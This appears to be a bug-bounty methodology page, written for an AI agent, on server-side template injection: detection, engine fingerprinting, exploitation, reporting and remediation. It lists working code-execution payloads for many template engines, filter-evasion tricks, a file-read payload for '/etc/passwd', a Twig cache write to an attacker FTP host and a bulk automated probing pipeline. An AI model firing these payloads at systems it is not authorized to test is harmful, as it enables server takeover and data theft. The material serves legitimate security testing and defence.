---
class: ssti
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
last-refresh: "2026-12-15"
source: "authored to vault conventions; facts verified against upstream sources 2026-12-02; supplement 1 2026-12-15: engine-coverage gaps (Node/Django/Handlebars), gadget and filter-bypass additions, advisory-verified product homes — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "upstream facts: PortSwigger Web Security Academy (Server-side template injection; Exploiting SSTI — detect/identify/exploit model, polyglot, plaintext vs code context, decision tree, Mako/ERB/Velocity exploit forms; accessed 2026-12-02), OWASP WSTG 'Testing for Server-side Template Injection' (accessed 2026-12-02), Jinja/Flask documentation (autoescape is an XSS control; SandboxedEnvironment is the SSTI control; accessed 2026-12-02), PayloadsAllTheThings SSTI (engine fingerprints and native-code directives, cross-checked; accessed 2026-12-02), SSTImap project (maintained Tplmap successor; accessed 2026-12-02); corpus: 20 writeup files (marker-gated; internal coverage ledger); rewritten, not imported; supplement 1 2026-12-15: aw-junaid/bug-bounty SSTI.md and Server-Side Template Injection.md cheatsheet (MIT; accessed 2026-12-15) — product CVEs verified against primary advisories (Tandoor GHSA-r6rj-h75w-vj8v / CVE-2025-23211, Bagisto GHSA-5j4h-4f72-qpm6 / CVE-2026-21448 and GHSA-mqhg-v22x-pqj8 / CVE-2026-21449, Relate GHSA-v7x4-8gw7-v3q9 / CVE-2024-32406); additions-only"
---

# Server-Side Template Injection (SSTI) Methodology

Companion overview: [[ssti]]. Tools are named in prose; the tools vault
owns their reference pages. Per-engine exploitation detail (version-gated
sandbox escapes, subclass-walk gadget chains, the full object graph of a
given engine) lives in the corresponding unit of the technology vault —
this methodology owns the class-generic path to the crossing and the
first native-code directive, then dispatches by engine.

Discipline for every phase: single-request, low-volume probing; confirm
the data/code crossing with the smallest possible payload before
reaching for code execution; run state-changing or shell payloads only
under written authorization and stop at proof. Never pull production
secrets to make a point — read a synthetic marker file or the process
environment of a test identity instead.

## 1. The SSTI model in one page

The caller's input is concatenated into template *source* and the engine
compiles and evaluates it, instead of being bound as inert context
*data*. Work the chain in order: find the sink, confirm the crossing,
identify the engine, map the reachable object graph, escape any
sandbox/filter, report the position. Two evidence levels stay separate
throughout: **crossing confirmed** (your expression was evaluated) and
**code execution demonstrated** (the object graph reached native code).
The first is the vulnerability; the second is the escalation ceiling and
a distinct claim.

### Where the money is (triage priority)

1. Unsandboxed logic-ful engine — read the docs, one native-code
   directive, RCE as the render identity.
2. Sandboxed logic-ful engine — RCE behind a version-gated sandbox
   escape; reach confirmed now, execution after the escape.
3. File read / path traversal through the engine — arbitrary file
   disclosure even where RCE is blocked.
4. Secret/context disclosure — `config`, environment variables, and
   developer-supplied objects leaking credentials and internal topology.
5. Logic-less engine or bound-only reflection — crossing may be limited
   or absent; confirm before claiming, triage lower.

### Triage intake — answers that set the plan

1. **Observability.** Is the rendered output returned to you (full),
   partial (error text, status, a derived artifact like a PDF), or
   never returned (blind — templated email, background report,
   admin-rendered content)? This decides Phase 1's confirmation channel.
2. **Context of the crossing.** Plaintext context (your input is the
   template, e.g. `render("Hello " + name)`) or code context (your input
   lands *inside* an existing expression, e.g. `{{ "Hi " + greeting }}`
   where you control `greeting`)? The breakout differs (Phase 1).
3. **Which engine?** The host language and engine set the entire
   exploitation plan (Phase 2). Unknown until fingerprinted — do not
   assume from the framework.
4. **Who renders, under what identity, and when?** The web process, a
   queued mail/report worker, or an admin preview? A field you can
   *write* may only render later under a *different* principal — record
   the write and the trigger as two facts, as for any second-order sink.

### Scope discipline (applies to every phase)

- Confirm with arithmetic or an OAST callback before any shell payload.
- Read-only reach first; state-changing engine features and RCE
  one-liners only after separate agreement, and stop at proof.
- Demonstrate secret exposure against a test identity or a marker file
  you planted; do not exfiltrate production data.
- For blind sinks, prefer a single correlated OAST canary over volume.

## Phase 0 — Find the injection surface

### 0.1 Reflection is the first cue, not the finding

Any place your input is later displayed is a candidate. Submit a benign
unique marker and find where it echoes; each echo is a spot to test the
crossing. Field-name lexicon that tends to reach a template pass:

    name display_name username nickname signature bio title subject
    message body comment description template content preview
    greeting salutation footer header label text note custom_*
    email_template report_name invoice_* merge_* placeholder locale

Field names are reading cues, not findings — `template` may be a safe
enum and `name` may be concatenated into template source. Prefer the
feature over the field.

### 0.2 Feature homes that render through an engine

- **Personalized messaging** — email/SMS/notification bodies with a
  user-supplied name, signature, subject, or "custom message". Usually
  blind; the rendered artifact never comes back to you.
- **Report / invoice / document builders** — merge fields and
  user-authored templates, especially where export is PDF/print.
- **CMS theme, snippet, and campaign editors** — template source edited
  directly by a privileged role; the crossing is by design, the finding
  is identity and reach.
- **Wiki/markdown and i18n/localization** — content and translation
  strings passed through a template pass before display.
- **Preview endpoints** — "render this template" features; confirm the
  real engine and real context objects are in play.

### 0.3 Products that template by design

If the target is a known product with a templating or merge-field
feature, grep its advisory history for SSTI before testing generically —
Freemarker, Velocity, Twig, and Spring/Thymeleaf injections ship as
named CVEs with version gates, and a matching advisory is a faster,
report-grade path.

### 0.4 First 15 minutes checklist

- Inventory every surface where your input is reflected or stored for
  later display.
- Flag messaging, report/export, CMS-editor, and preview features.
- Drop the detection probe (Phase 1) into every candidate in one pass,
  in both plaintext and code-context forms.
- Fingerprint the product for known template-engine CVEs.

## Phase 1 — Confirm the crossing

The goal is a single observation that survives "what else could have
produced this?": your expression was *evaluated*, not merely reflected.

### 1.1 Reflection vs evaluation

First separate SSTI from plain reflected output. If the literal
`${7*7}` / `{{7*7}}` comes back unchanged, it is reflection (test for
XSS instead). If it comes back as `49`, an engine evaluated it — the
crossing. A plain echo of `7*7` is not SSTI.

### 1.2 Polyglot fuzz

A single sequence of template metacharacters probes several engines at
once; an exception or a malformed render is the signal that input is
being parsed as template syntax:

    ${{<%[%'"}}%\

Fuzzing is inconclusive on its own (an engine may swallow the error) —
always also run the context-specific probes below.

### 1.3 Plaintext context (your input is the template)

Server shape `render("Hello " + name)`. Inject the arithmetic probe and
read the rendered output:

    name=${7*7}      -> "Hello 49"   (dollar-brace engines)
    name={{7*7}}     -> "Hello 49"   (double-brace engines)
    name={7*7}       -> "Hello 49"   (Smarty, single brace)
    name=<%= 7*7 %>  -> "Hello 49"   (ERB / Ruby)
    name=*{7*7}      -> "Hello 49"   (Thymeleaf / Spring EL)

A rendered `49` is the proof of concept; the exact delimiter that fires
narrows the engine (Phase 2).

### 1.4 Code context (your input lands inside an expression)

Server shape `render("Hello {{ " + greeting + " }}")`, where you control
`greeting` inside an existing expression. Step out, then evaluate:

1. `greeting=foo<tag>` — a blank, encoded, or errored tag suggests no
   direct HTML injection.
2. `greeting=foo}}<tag>` — if `<tag>` renders as raw HTML after the
   `}}` closes the expression, you have broken out of the expression
   into template text; now inject a fresh expression such as
   `{{7*7}}`. An error or blank may mean the wrong engine delimiter —
   retry with the engine-appropriate syntax from 1.3.

### 1.5 Blind confirmation decision table

When the rendered output is not returned (templated email, background
report, admin-only render), pick the channel by what the position allows
— same discipline as any blind injection:

- **Error channel** — submit invalid template syntax and watch for an
  engine error surfaced anywhere (API response, logs you can read, an
  error email). Engine errors frequently name the engine and version
  (e.g. an `<%=foobar%>` NameError identifies Ruby ERB), confirming the
  crossing and Phase 2 at once.
- **Out-of-band (OAST)** — once you have a candidate engine, use a
  minimal native-code directive that makes the host language perform a
  DNS/HTTP lookup to a canary domain (a language HTTP client or a
  shelled `nslookup`/`curl` of `CANARY`). A correlated interaction
  establishes both evaluation and native-code reach. Distinguish it
  from a URL-preview/fetch feature by using a context no fetcher
  touches.
- **Timing** — a native-code `sleep` behind the crossing, measured
  against a baseline repeat. Account for queue and worker latency before
  trusting the delta; a mail worker's scheduling noise is large.
- **Side-effect** — write a marker file through the engine, then read it
  back via any file-read primitive (second-order confirmation) where no
  egress exists.

### 1.6 Claim discipline

Record per claim: the exact field and context (plaintext/code), the
probe, the observed output, and the binding to the same
request/object/worker where identifiers exist. Keep the states explicit:
*reflection only*, *crossing confirmed* (expression evaluated), *native
code reached* (OAST/side-effect), *RCE demonstrated*. A `49` is a
crossing, never yet an RCE; an engine-named error is a crossing plus a
fingerprint, never yet execution.

## Phase 2 — Identify the engine and map the capability

### 2.1 Fingerprint by differential response

The same delimiter can fire in multiple engines, so narrow by elimination
rather than concluding from one success. Verified distinguishers:

| Probe | Result | Narrows to |
|---|---|---|
| `{{7*7}}` | `49` | double-brace family (Jinja2, Twig) |
| `{{7*'7'}}` | `7777777` | Jinja2 (Python repeats the string) |
| `{{7*'7'}}` | `49` | Twig (PHP coerces to int) |
| `${7*7}` | `49` | dollar-brace family (Freemarker, Velocity, Mako) |
| `<%= 7*7 %>` | `49` | ERB (Ruby); Mako uses `<% %>` for code, `${}` for output |
| `*{7*7}` | `49` | Thymeleaf / Spring EL |
| `{7*7}` | `49` | Smarty (single brace, PHP) |
| `a{*comment*}b` | `ab` | Smarty (comment syntax stripped) |
| invalid syntax | engine-named error | whatever the stack trace reveals |

Submitting deliberately invalid syntax is often the fastest identifier:
template engines name themselves (and sometimes their version) in error
messages. It fails where errors are suppressed — fall back to the
differential probes.

### 2.2 Logic-ful vs logic-less — the capability ceiling

Classify the engine before pricing the finding:

- **Logic-ful** (Jinja2, Twig, Freemarker, Velocity, Smarty, ERB, Mako,
  Tornado, Thymeleaf): the expression language reaches objects,
  host-language types, or native-code directives — trends to RCE and
  file access.
- **Logic-less** (Mustache, pure Handlebars): expressions are limited to
  data access — frequently caps at information disclosure, and the
  crossing may need chaining with another weakness to matter.

### 2.3 Sandbox check

Determine whether the engine runs in a restricted mode before investing
in a native-code chain. Jinja2's `SandboxedEnvironment`, Twig's sandbox
extension, and Thymeleaf's expression restrictions block attribute or
callable access that the default environments allow. A sandbox turns the
finding into "reach confirmed, execution pending a version-gated escape"
(Phase 3). Probe object access minimally (e.g. a benign attribute read)
and note whether it is refused.

### 2.4 Explore the object graph

Read the engine's documentation for a `self`/environment object and for
framework-shipped globals — "thirty seconds of docs" often reaches
native code without subclass-walking:

- **Context dump** — render the top-level context / config object to
  enumerate what is reachable: Flask `{{ config }}`, Java
  `${T(java.lang.System).getenv()}` for environment variables.
- **Framework globals** — Flask exposes `request`, `config`, `cycler`,
  `lipsum`, `joiner`; Twig exposes `_self`; Velocity exposes tool
  objects. Developer-supplied objects bound into the context are the
  highest-value and least-documented — enumerate and study them per
  target.

### 2.5 What the position buys (before RCE)

Even where RCE is blocked, enumerate the lower-impact outcomes and report
them: arbitrary file read / path traversal through the engine, context
and environment-variable disclosure (credentials, internal hostnames,
tokens), and access to developer objects that expose privileged methods.
Rule RCE out explicitly rather than assuming it — PortSwigger's own
guidance is that RCE is not always achievable and the other outcomes are
still worth pursuing.

## Phase 3 — Escape to code

### 3.1 First native-code directive by engine

Once the engine is known, the shortest path is usually a documented
native-code construct. These are the class-generic demonstrations; the
engine's own unit in the technology vault owns the deeper gadget walks,
version gates, and object-graph detail. Representative first directives
(swap `id` for a benign marker when authorization is limited):

- **Jinja2 (Python)** — framework globals reach `os`:
  `{{ lipsum.__globals__['os'].popen('id').read() }}` or
  `{{ cycler.__init__.__globals__.os.popen('id').read() }}`; the config
  route `{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}`;
  the classic walk `{{ ''.__class__.__mro__[1].__subclasses__() }}` —
  subclass indices vary by Python version and installed packages, so do
  not hardcode an index across targets.
- **Twig (PHP)** — modern reliable forms are the `filter`/`map`
  callbacks: `{{ ['id']|filter('system') }}`,
  `{{ ['id']|map('system')|join }}`; legacy Twig 1.x used
  `{{ _self.env.registerUndefinedFilterCallback('system') }}`.
- **Freemarker (Java)** — the `Execute` utility:
  `${"freemarker.template.utility.Execute"?new()("id")}`; older
  (`< 2.3.30`) sandbox bypasses go through `classloader.loadClass`.
- **Velocity (Java)** — the class tool:
  `$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")`.
- **ERB (Ruby)** — Ruby runs directly: `<%= system("id") %>`,
  `` <%= `id` %> ``, `<%= File.read('/etc/passwd') %>`.
- **Mako (Python)** — embedded Python:
  `<% import os %>${os.popen('id').read()}`.
- **Tornado (Python)** — `{% import os %}{{ os.popen('id').read() }}`.
- **Smarty (PHP)** — PHP functions reachable from the template:
  `{system('id')}`; legacy `{php}...{/php}` blocks.
- **Thymeleaf (Spring)** — expression preprocessing evaluates
  `__${...}__` before normal processing:
  `__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x`.

### 3.2 Filter / blacklist evasion

When the application blocks characters or keywords, exploit the gap
between its ad-hoc filter and the engine's own parser — the same
two-parser seam that defeats other injection filters:

| Filter | Evasion (Jinja2 shown; the pattern generalizes) | Note |
|---|---|---|
| blocks `__` (dunder) | subscript or `attr()`: `request['__class__']`, `request\|attr('__class__')` | avoids the literal dunder in source |
| blocks `.` attribute access | `[]` subscript or the `attr()` filter | same reachability, different syntax |
| blocks `[` / quotes | `\|attr(...)` filter chains | no brackets or literals in the path |
| blocks a string (`os`, `system`) | build it at runtime: concat `'o'+'s'`, `\|join`, char codes, hex | the banned token never appears literally |
| blocks `{{` / `}}` | statement tags `{% ... %}`, or another engine delimiter (`${}`, `<% %>`) | output vs control syntax |
| WAF / encoding layer | URL/unicode/double-encode where a decode hop precedes the parser | depends on decode order [VERIFY per target] |

Record which families fail — that map is the filter's signature and
tells you which primitives survive for escalation.

### 3.3 Sandbox escape

A present sandbox (2.3) restricts the object graph, not the crossing.
Escapes are engine- and version-specific: Twig and Thymeleaf sandbox
bypasses are published against specific version ranges, and Jinja2's
`SandboxedEnvironment` has historically been escaped through callables
it failed to restrict. Treat each escape as its own sub-finding with a
version gate, and hand the deep chain to the engine's technology-vault
unit — this methodology's job ends at establishing that the sandbox is
present and reach is confirmed.

## Phase 4 — Report

### 4.1 Impact framing

Report the position, as a chain, keeping the two evidence levels
distinct: **caller prerequisites → the data/code crossing (engine named)
→ reachable object graph → demonstrated consequence → unverified
dependencies.** Do not inflate a confirmed crossing into claimed RCE,
and do not dismiss a crossing because RCE was blocked — file read,
secret disclosure, and context exposure are reportable on their own.

Illustrative chains (format, not a scoring table):

- unauthenticated caller → plaintext-context crossing in an unsandboxed
  Jinja2 render → `os.popen` reached → command output returned → critical
  (RCE as the render identity; onward host reach not verified)
- authenticated low-privilege caller → crossing in a templated email
  (blind) → OAST callback via native code → high; RCE ceiling pending
  an in-band channel, worker identity unverified
- authenticated caller → crossing in a sandboxed engine → attribute read
  confirmed, escape not demonstrated → medium; reach without execution
  until a version-matched escape is shown
- any caller → crossing → `config`/environment dump with credentials →
  high on the disclosed secret, independent of RCE

If the program requests CVSS, record both score and vector, and separate
impact on the vulnerable system from impact on systems reached through a
disclosed credential or command execution.

### 4.2 Evidence to capture

- The exact field, context (plaintext/code), and probe that fired.
- The arithmetic/evaluated result and, for blind cases, the correlated
  OAST interaction (canary, timestamp, protocol) or timing baseline.
- The engine fingerprint (which differential probe, or the error text —
  redacted of real secrets).
- For execution: the benign-marker command output or the planted-file
  read-back, bound to the originating request/worker.
- For disclosure: the specific config key or file path reached, using a
  synthetic target where possible.

### 4.3 Remediation (report-grade)

**Design A — bind data, never build source.** The one durable fix: pass
caller input as a *context variable* to a fixed, developer-authored
template; never concatenate it into the template string.

```python
# VULNERABLE — user value concatenated into template SOURCE
from flask import request
from jinja2 import Template

def greet():
    name = request.args.get("name", "")
    return Template("Hello " + name).render()      # name becomes template source
```

```python
# SECURE — fixed template, user value BOUND as context data
from flask import request, render_template

def greet():
    name = request.args.get("name", "")
    return render_template("greet.html", name=name)  # template: "Hello {{ name }}"
```

The crossing is closed because `name` is never parsed as template
grammar — it is substituted as data, and auto-escaping handles the
separate XSS concern. Avoid `render_template_string` (and any
build-the-template-then-render pattern) on request-derived input
entirely.

**Design B — when users must supply templates.** Where the feature
genuinely requires user-authored templates (campaign editors, report
builders), render them in a sandboxed environment with the dangerous
surface removed — Jinja2's `SandboxedEnvironment`, Twig's sandbox policy
restricting tags/filters/methods, a logic-less engine (Mustache) where
expressiveness is not needed — and run the render in an isolated,
least-privilege worker with no ambient credentials and constrained
egress as defense in depth. Treat the sandbox as a control with known
bypasses, not a guarantee: keep the engine patched to a version past the
published escapes, and keep the render identity minimal so an escape
buys little.

Both designs: auto-escaping is an XSS control and does not substitute
for either fix; validate the engine version against known SSTI/sandbox
CVEs; and never echo raw template-engine errors to the caller.

## Appendix — tool mapping (tools vault owns the pages)

- **SSTImap** — the maintained successor to Tplmap; detects and exploits
  SSTI and code injection across the common engines, automating
  fingerprinting and sandbox-escape payloads. Record the engine it
  claims and verify the crossing manually — an automated classification
  is not an impact assessment.
- **Tplmap** — the original automation (now unmaintained, Python 2);
  historical reference for the technique set SSTImap continues.
- **Backslash Powered Scanner** — Burp extension that surfaces template
  (and other) injection by probing parser behavior rather than fixed
  signatures; useful for finding the crossing on unknown engines.
- **Burp Collaborator / interactsh** — OAST canary generation and
  interaction logging for blind confirmation (1.5).
- **Burp Repeater / Intruder** — manual iteration of probes and
  engine-name brute-forcing of context variables; keep a readable record
  of the benign controls.
- **Hackvertor** — Burp extension for the encoding/obfuscation
  transforms used in filter evasion (3.2).

## References

- PortSwigger Web Security Academy — Server-side template injection,
  and Exploiting server-side template injection vulnerabilities
  (detect/identify/exploit model, polyglot `${{<%[%'"}}%\`, plaintext
  vs code context, `{{7*'7'}}` divergence, Mako/ERB/Velocity exploit
  forms, impact and sandbox notes) — accessed 2026-12-02.
- OWASP Web Security Testing Guide — Testing for Server-side Template
  Injection (detect / identify engine / build exploit; tooling) —
  accessed 2026-12-02.
- Jinja documentation — `SandboxedEnvironment`; Flask documentation —
  autoescape behavior and `render_template_string` (autoescape is an XSS
  control, the sandbox is the SSTI control) — accessed 2026-12-02.
- PayloadsAllTheThings — Server-Side Template Injection (engine
  fingerprints and native-code directives, cross-checked against engine
  documentation) — accessed 2026-12-02.
- SSTImap project repository (maintained Tplmap successor; capability
  set) — accessed 2026-12-02.

## Supplement (2026-12-15) — engine-coverage gaps, filter bypasses, advisory-verified product homes

Source: aw-junaid/bug-bounty SSTI methodology and cheatsheet,
rewritten, additions-only. Most of both files duplicates the phases
above — the detection polyglot, arithmetic probes, engine
differentials, blind decision table, and the first directives 3.1
already lists for Jinja2, Twig, Smarty, Freemarker, Velocity, ERB,
Mako, Tornado, and Thymeleaf. Nine deltas survived the diff; every
product CVE below was verified against its primary advisory.

1. **Node-family engines absent from 3.1.** Pug/Jade compiles embedded
   code directly: `#{process.mainModule.require('child_process').execSync('id')}`.
   EJS templates are JavaScript, and `<%- ... %>`
   emits unescaped expression output, so the whole object graph is
   reachable. Nunjucks reaches it through
   `{{ global.process.mainModule.require('child_process').execSync('id') }}`.
   Django's engine carries a built-in `{% debug %}` tag that dumps the
   render context — a one-token disclosure probe when attacker text
   reaches template source.

2. **Handlebars is not safely "logic-less".** 2.2 prices pure
   Handlebars as data-access-capped; the default Node library has
   documented constructor-walk gadgets reachable from an attacker
   template (the `{{#with (lookup this.constructor.constructor
   'return process.mainModule...')()}}` family). Treat a Handlebars
   crossing as RCE-capable until version and configuration say
   otherwise — do not close the finding on the engine family alone.

3. **Jinja2: select the class by name, not by index.** 3.1 warns that
   subclass indices vary across Python versions; the answer is a loop
   that finds the class at render time:

       {% for c in [].__class__.__base__.__subclasses__() %}
         {% if c.__name__ == 'Popen' %}
           {{ c('id', shell=True, stdout=-1).communicate() }}
         {% endif %}
       {% endfor %}

   Flask's context functions are additional object-graph roots:
   `url_for.__globals__` and `get_flashed_messages.__globals__` reach
   `__builtins__` and `__import__('os')` the same way `lipsum` and
   `cycler` do.

4. **Smarty additions.** `{$smarty.version}` is a one-token engine and
   version fingerprint. Where `{php}` blocks are gone, `{if
   system('id')}{/if}` still evaluates inside the tag; the
   `Smarty_Internal_Write_File::writeFile(...)` form writes a file
   through the engine when function calls are otherwise unreachable.

5. **Twig additions.** The legacy 1.x chain in 3.1 needs its second
   step: `{{_self.env.registerUndefinedFilterCallback('exec')}}`
   followed by `{{_self.env.getFilter('id')}}` fires the callback. The
   cache-write route is `_self.env.setCache('ftp://ATTACKER/')` then
   `_self.env.loadTemplate('...')`, landing template content on an
   attacker-controlled store.

6. **Freemarker without the Execute class.**
   `<#assign ex="freemarker.template.utility.ObjectConstructor"?new()>`
   then `${ex("java.lang.ProcessBuilder","id").start()}` constructs and
   starts the builder directly — the documented alternative when the
   `Execute` utility is unavailable.

7. **Split the expression across fields.** Where the application
   concatenates several caller-controlled fields into one template
   source and validates each field independently, the per-field filter
   loses: open an expression and a string literal in field one
   (`{{ 7*7 ~ "`), close it in field two (`" }}`). The literal absorbs
   the glue markup the application inserts between the fields, and the
   concatenated source parses. The same two-parser seam as 3.2's
   keyword-splitting, one level up.

8. **Bulk probe pipeline.** Mine archived URLs, substitute a unique
   arithmetic marker for every parameter value (qsreplace-class
   substitution such as `ssti{{9*9}}`), replay the batch, and grep
   responses for the evaluated form (`ssti81`) — a crossing found
   without opening a single page. Probe headers alongside parameters:
   `X-Forwarded-For` and `User-Agent` reach template passes in log,
   notify, and render features.

9. **Advisory-verified product homes (grep these before testing
   generically, per 0.3).** Tandoor Recipes CVE-2025-23211 (GHSA-
   r6rj-h75w-vj8v) — Jinja2 SSTI in recipe instructions, any
   authenticated user, fixed 1.5.24; the markdown pass neutralises
   `_`, `*`, backticks, and link syntax, so stock payloads die and
   `|attr()`-chain forms with escaped dunders survive — a live lesson
   that a crossing behind a rendering pass needs filter-adapted
   payloads — and Docker Compose deployments render as root. Bagisto
   CVE-2026-21448 (GHSA-5j4h-4f72-qpm6, fixed 2.3.10) — checkout
   address fields carry `{{7*7}}` that renders as `49` in the admin
   order view: low-privilege write, admin render, the second-order
   shape of intake question 4. Bagisto CVE-2026-21449 (GHSA-mqhg-
   v22x-pqj8) — the same shape in profile first/last name. Relate
   CVE-2024-32406 (GHSA-v7x4-8gw7-v3q9, fixed 2024.1) — a
   user-controlled exam-ticket format compiled as Jinja2.
